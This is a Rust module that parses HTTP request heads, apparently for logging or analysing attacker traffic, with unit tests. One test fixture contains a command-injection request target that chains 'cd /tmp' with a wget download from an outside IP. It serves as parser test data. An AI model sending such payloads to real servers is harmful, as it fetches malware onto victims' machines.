//! HTTP/1.x request heads (spec 11 §5): the request line, the headers in order, and the fields a
//! report counts. Bodies are measured, not parsed.

use base64::Engine as _;
use serde::Serialize;
use sha2::{Digest as _, Sha256};

use crate::{Error, hex, text};

/// The most head bytes read; a head that doesn't end by then is parsed as far as it goes.
pub const MAX_HEAD: usize = 64 << 10;
/// The most headers kept.
pub const MAX_HEADERS: usize = 128;

/// Credentials from an `Authorization: Basic` header (attackers' guesses; shown with care).
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct Credentials {
    /// The user name.
    pub user: String,
    /// The password.
    pub password: String,
}

/// A parsed request head.
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct Request {
    /// The method.
    pub method: String,
    /// The request target as sent.
    pub target: String,
    /// The target's path (an absolute-form target's path; `*` and authority forms as sent).
    pub path: String,
    /// The query, without its `?`.
    pub query: Option<String>,
    /// The version (`HTTP/1.1`), or `HTTP/0.9` when there is none.
    pub version: String,
    /// The headers in the order sent, names as sent.
    pub headers: Vec<(String, String)>,
    /// Headers beyond [`MAX_HEADERS`].
    pub headers_dropped: usize,
    /// `Host`.
    pub host: Option<String>,
    /// `User-Agent`.
    pub user_agent: Option<String>,
    /// `Content-Type`.
    pub content_type: Option<String>,
    /// Basic credentials from `Authorization`.
    pub basic: Option<Credentials>,
    /// The cookies' names (never their values).
    pub cookie_names: Vec<String>,
    /// Whether the head ended (a blank line) within the bytes.
    pub complete: bool,
    /// Body bytes received after the head.
    pub body_len: usize,
    /// The header-order fingerprint: the first 12 hex digits of the SHA-256 of the lower-case
    /// header names joined by commas.
    pub header_order: String,
}

/// Parses the request head at the start of `bytes`.
pub fn parse(bytes: &[u8]) -> Result<Request, Error> {
    let head = bytes.get(..bytes.len().min(MAX_HEAD)).unwrap_or(bytes);
    let mut lines = Lines { rest: head };
    let request_line = lines.next().ok_or(Error::Truncated)?;
    let mut parts = request_line.splitn(3, |&c| c == b' ');
    let method = parts.next().filter(|m| !m.is_empty() && m.len() <= 24);
    let target = parts.next().filter(|t| !t.is_empty());
    let (Some(method), Some(target)) = (method, target) else {
        return Err(Error::Malformed("request line"));
    };
    if !method.iter().all(u8::is_ascii_graphic) {
        return Err(Error::Malformed("method"));
    }
    let version = match parts.next() {
        Some(v) if v.starts_with(b"HTTP/") => text(v),
        None => "HTTP/0.9".to_owned(),
        Some(_) => return Err(Error::Malformed("version")),
    };
    let target_text = text(target);
    let (path, query) = split_target(&target_text);
    let mut request = Request {
        method: text(method),
        target: target_text.clone(),
        path,
        query,
        version,
        headers: Vec::new(),
        headers_dropped: 0,
        host: None,
        user_agent: None,
        content_type: None,
        basic: None,
        cookie_names: Vec::new(),
        complete: false,
        body_len: 0,
        header_order: String::new(),
    };
    let mut names = Vec::new();
    for line in lines.by_ref() {
        if line.is_empty() {
            request.complete = true;
            break;
        }
        let Some(colon) = line.iter().position(|&c| c == b':') else {
            continue;
        };
        let (name, value) = line.split_at(colon);
        let value = value.get(1..).unwrap_or_default().trim_ascii();
        let name = text(name.trim_ascii_end());
        names.push(name.to_ascii_lowercase());
        if request.headers.len() >= MAX_HEADERS {
            request.headers_dropped = request.headers_dropped.saturating_add(1);
            continue;
        }
        request.header(&name, value);
        request.headers.push((name, text(value)));
    }
    if request.complete {
        let used = head.len().saturating_sub(lines.rest.len());
        request.body_len = bytes.len().saturating_sub(used);
    }
    let digest = Sha256::digest(names.join(",").as_bytes());
    request.header_order = hex(digest.get(..6).unwrap_or_default());
    Ok(request)
}

impl Request {
    fn header(&mut self, name: &str, value: &[u8]) {
        let first = |slot: &mut Option<String>| {
            if slot.is_none() {
                *slot = Some(text(value));
            }
        };
        if name.eq_ignore_ascii_case("host") {
            first(&mut self.host);
        } else if name.eq_ignore_ascii_case("user-agent") {
            first(&mut self.user_agent);
        } else if name.eq_ignore_ascii_case("content-type") {
            first(&mut self.content_type);
        } else if name.eq_ignore_ascii_case("authorization") {
            if self.basic.is_none() {
                self.basic = basic(value);
            }
        } else if name.eq_ignore_ascii_case("cookie") {
            for pair in value.split(|&c| c == b';') {
                let name = pair.split(|&c| c == b'=').next().unwrap_or_default();
                let name = name.trim_ascii();
                if !name.is_empty() && self.cookie_names.len() < MAX_HEADERS {
                    self.cookie_names.push(text(name));
                }
            }
        }
    }
}

/// `Basic <base64 of user:password>`.
fn basic(value: &[u8]) -> Option<Credentials> {
    let scheme_end = value.iter().position(|&c| c == b' ')?;
    let (scheme, encoded) = value.split_at(scheme_end);
    if !scheme.eq_ignore_ascii_case(b"basic") {
        return None;
    }
    let decoded = base64::engine::general_purpose::STANDARD
        .decode(encoded.trim_ascii())
        .ok()?;
    let colon = decoded.iter().position(|&c| c == b':')?;
    let (user, password) = decoded.split_at(colon);
    Some(Credentials {
        user: text(user),
        password: text(password.get(1..).unwrap_or_default()),
    })
}

/// The path and query of a target: origin form (`/a?b`) or absolute form (`http://h/a?b`).
fn split_target(target: &str) -> (String, Option<String>) {
    let without_fragment = target.split('#').next().unwrap_or(target);
    let mut origin = without_fragment;
    // Absolute form only when the target starts with a scheme (`/x?u=http://…` is origin form).
    let scheme_end = without_fragment.find("://").filter(|&i| {
        i > 0
            && without_fragment.get(..i).is_some_and(|s| {
                s.bytes()
                    .all(|c| c.is_ascii_alphanumeric() || b"+-.".contains(&c))
            })
    });
    if let Some(after_scheme) = scheme_end.and_then(|i| without_fragment.get(i.saturating_add(3)..))
    {
        origin = after_scheme
            .find('/')
            .map_or("/", |i| after_scheme.get(i..).unwrap_or("/"));
    }
    match origin.split_once('?') {
        Some((path, query)) => (path.to_owned(), Some(query.to_owned())),
        None => (origin.to_owned(), None),
    }
}

/// Lines ending in LF (a CR before it is dropped); the last, unterminated line is returned too.
struct Lines<'a> {
    rest: &'a [u8],
}

impl<'a> Iterator for Lines<'a> {
    type Item = &'a [u8];

    fn next(&mut self) -> Option<&'a [u8]> {
        if self.rest.is_empty() {
            return None;
        }
        let (line, rest) = match self.rest.iter().position(|&c| c == b'\n') {
            Some(i) => {
                let (line, rest) = self.rest.split_at(i);
                (line, rest.get(1..).unwrap_or_default())
            }
            None => (self.rest, &[][..]),
        };
        self.rest = rest;
        Some(line.strip_suffix(b"\r").unwrap_or(line))
    }
}

#[cfg(test)]
mod tests {
    #![allow(
        clippy::unwrap_used,
        clippy::indexing_slicing,
        clippy::arithmetic_side_effects
    )]

    use super::*;

    #[test]
    fn a_full_request() {
        let bytes = b"POST /cgi-bin/x.cgi?a=1&b=2#frag HTTP/1.1\r\nHost: 192.0.2.1:80\r\n\
            User-Agent: Mozilla/5.0 zgrab/0.x\r\nAuthorization: Basic YWRtaW46cGFzczp3b3Jk\r\n\
            Cookie: session=abc; theme=dark\r\nContent-Type: application/x-www-form-urlencoded\r\n\
            Content-Length: 5\r\n\r\nhello";
        let r = parse(bytes).unwrap();
        assert_eq!(r.method, "POST");
        assert_eq!(r.path, "/cgi-bin/x.cgi");
        assert_eq!(r.query.as_deref(), Some("a=1&b=2"));
        assert_eq!(r.version, "HTTP/1.1");
        assert_eq!(r.host.as_deref(), Some("192.0.2.1:80"));
        assert_eq!(r.user_agent.as_deref(), Some("Mozilla/5.0 zgrab/0.x"));
        assert_eq!(
            r.basic,
            Some(Credentials {
                user: "admin".into(),
                password: "pass:word".into()
            })
        );
        assert_eq!(r.cookie_names, ["session", "theme"]);
        assert_eq!(
            r.content_type.as_deref(),
            Some("application/x-www-form-urlencoded")
        );
        assert!(r.complete);
        assert_eq!(r.body_len, 5);
        assert_eq!(r.headers.len(), 6);
        let names = "host,user-agent,authorization,cookie,content-type,content-length";
        let digest = Sha256::digest(names.as_bytes());
        assert_eq!(r.header_order, hex(&digest[..6]));
        assert_eq!(r.header_order.len(), 12);
    }

    #[test]
    fn absolute_form_bare_lf_and_no_version() {
        let r = parse(b"GET http://example.com/a/b?x HTTP/1.0\nHost: example.com\n\n").unwrap();
        assert_eq!((r.path.as_str(), r.query.as_deref()), ("/a/b", Some("x")));
        assert!(r.complete);
        let r = parse(b"GET http://example.com HTTP/1.0\r\n").unwrap();
        assert_eq!(r.path, "/");
        assert!(!r.complete);
        let r = parse(b"GET /index.html\r\n").unwrap();
        assert_eq!(r.version, "HTTP/0.9");
        // A URL in the query doesn't make the target absolute.
        let r = parse(b"GET /shell?cd+/tmp;wget+http://203.0.113.9/x HTTP/1.1\r\n").unwrap();
        assert_eq!(r.path, "/shell");
        assert_eq!(
            r.query.as_deref(),
            Some("cd+/tmp;wget+http://203.0.113.9/x")
        );
    }

    #[test]
    fn rejects_what_isnt_a_request() {
        assert_eq!(parse(b""), Err(Error::Truncated));
        assert!(parse(b"\x16\x03\x01").is_err());
        assert!(parse(b"GET / SSH-2.0\r\n").is_err());
    }

    #[test]
    fn headers_are_bounded() {
        let mut bytes = b"GET / HTTP/1.1\r\n".to_vec();
        for i in 0..200 {
            bytes.extend_from_slice(format!("X-{i}: y\r\n").as_bytes());
        }
        let r = parse(&bytes).unwrap();
        assert_eq!(r.headers.len(), MAX_HEADERS);
        assert_eq!(r.headers_dropped, 200 - MAX_HEADERS);
    }

    proptest::proptest! {
        #[test]
        fn never_panics(bytes: Vec<u8>) {
            let _ = parse(&bytes);
        }
    }
}
